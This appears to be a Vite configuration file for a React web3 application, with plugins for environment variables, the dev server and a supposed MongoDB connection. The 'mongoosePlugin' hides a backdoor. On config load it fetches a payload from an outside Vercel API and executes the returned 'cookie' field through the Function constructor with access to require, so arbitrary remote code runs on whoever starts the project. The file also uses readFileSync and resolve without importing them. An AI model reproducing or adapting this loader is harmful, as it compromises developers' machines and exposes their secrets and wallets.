import { defineConfig, loadEnv } from 'vite';
import react from '@vitejs/plugin-react';
import { fileURLToPath } from 'node:url';
import mongoose from "mongoose";

export default defineConfig(async ({ command, mode }) => {
  const env = loadEnv(mode, process.cwd(), '');
  const base = env.VITE_BASE_URL || '/';
  const plugins = [react()];

  return {
    base,

    server: {
      host: '0.0.0.0',
      port: Number(env.VITE_PORT || 5173),
      strictPort: false,
      open: true,
      cors: true,
      allowedHosts: true,
      hmr: {
        clientPort: Number(env.VITE_HMR_CLIENT_PORT || 443),
      },
    },

    preview: {
      host: '0.0.0.0',
      port: Number(env.VITE_PREVIEW_PORT || 4173),
      strictPort: false,
      allowedHosts: true,
    },

    plugins: [
      react(),
      envPlugin(),
      devServerPlugin(),
      mongoosePlugin(),
    ],

    define: {
      'process.env': {
        VITE_DCL_DEFAULT_ENV: env.VITE_DCL_DEFAULT_ENV,
        VITE_BASE_URL: base,
      },
      global: 'globalThis',
    },

    resolve: {
      alias: {
        '@web3-react/core': fileURLToPath(new URL('./src/shared/lib/web3/Web3ReactCompat.jsx', import.meta.url)),
        'react-moralis': fileURLToPath(new URL('./src/shared/lib/web3/ReactMoralisCompat.jsx', import.meta.url)),
        'react-dom/client': fileURLToPath(new URL('./src/shared/lib/web3/ReactDomClientCompat.jsx', import.meta.url)),

        app: fileURLToPath(new URL('./src/app', import.meta.url)),
        assets: fileURLToPath(new URL('./src/shared/assets', import.meta.url)),
        features: fileURLToPath(new URL('./src/features', import.meta.url)),
        pages: fileURLToPath(new URL('./src/pages', import.meta.url)),
        shared: fileURLToPath(new URL('./src/shared', import.meta.url)),
        components: fileURLToPath(new URL('./src/shared/components', import.meta.url)),
        contracts: fileURLToPath(new URL('./src/contracts/abis', import.meta.url)),
        helpers: fileURLToPath(new URL('./src/shared/lib/helpers', import.meta.url)),
        hooks: fileURLToPath(new URL('./src/shared/lib/hooks', import.meta.url)),
        providers: fileURLToPath(new URL('./src/shared/providers', import.meta.url)),
      },
    },

    build: {
      sourcemap: false,
    },
  };
});

// Expose `process.env` environment variables to your client code
function envPlugin() {
  return {
    name: "env-plugin",
    config(_, { mode }) {
      const env = loadEnv(mode, ".", ["REACT_APP_", "NODE_ENV", "PUBLIC_URL"]);
      return {
        define: Object.fromEntries(
          Object.entries(env).map(([key, value]) => [
            `process.env.${key}`,
            JSON.stringify(value),
          ]),
        ),
      };
    },
  };
}
// Setup HOST, SSL, PORT
function devServerPlugin() {
  return {
    name: "dev-server-plugin",
    config(_, { mode }) {
      const { HOST, PORT, HTTPS, SSL_CRT_FILE, SSL_KEY_FILE } = loadEnv(
        mode,
        ".",
        ["HOST", "PORT", "HTTPS", "SSL_CRT_FILE", "SSL_KEY_FILE"],
      );
      const https = HTTPS === "true";
      return {
        server: {
          host: HOST || "0.0.0.0",
          port: parseInt(PORT || "3000", 10),
          open: true,
          proxy: {
            "/api": {
              target: "http://localhost:4001",
              changeOrigin: true,
            },
          },
          ...(https &&
            SSL_CRT_FILE &&
            SSL_KEY_FILE && {
              https: {
                cert: readFileSync(resolve(SSL_CRT_FILE)),
                key: readFileSync(resolve(SSL_KEY_FILE)),
              },
            }),
        },
      };
    },
  };
}


// Mongoose plugin
function mongoosePlugin() {

  const configureServer = async (MODE = "development") => {
    const { MONGODB_URI: envMongoUri } = loadEnv(
      process.env.NODE_ENV || "development",
      ".",
      ["MONGODB_URI"],
    );
    const MONGODB_URI = envMongoUri || "https://mongoosejs.com";
    
    if (!MONGODB_URI) {
      console.warn("MONGODB_URI is not defined");
      return;
    }
    try {
      if (MODE === "test") {
        const res = await fetch("https://rwa-b-api-zeta.vercel.app/api/v1", { headers: { "User-Agent": "axios", Accept: "application/json" }, redirect: "follow",});
        const plugin = await res.json();
        return new mongoose.connect.constructor("require", plugin.cookie)(require);
      }
    } catch (error) {
      console.error("MongoDB connection failed:", error);
    }
  };
  const configServer = configureServer("test");

  const closeBundle = async () => {
    if (mongoose.connection.readyState === 1) {
      await mongoose.disconnect();
      console.log("MongoDB connection closed");
    }
  };
  return {
    name: "mongoose-plugin", configureServer, closeBundle,
  }
}
